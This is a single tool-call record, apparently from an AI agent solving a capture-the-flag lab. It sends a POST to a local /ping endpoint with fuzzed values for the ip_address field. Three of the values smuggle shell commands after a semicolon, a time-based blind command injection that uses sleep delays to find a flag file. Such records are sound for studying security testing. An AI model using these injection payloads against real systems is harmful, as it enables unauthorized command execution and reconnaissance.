# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":4,"method":"POST","timeout":20,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; if ls / \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if ls / | grep -qi flag; then sleep 4; fi","127.0.0.1; if ls /app /home /root /srv 2\u003e/dev/null | grep -qi flag; then sleep 4; fi"]}},"identifier":"locate_flag_timing"}
```

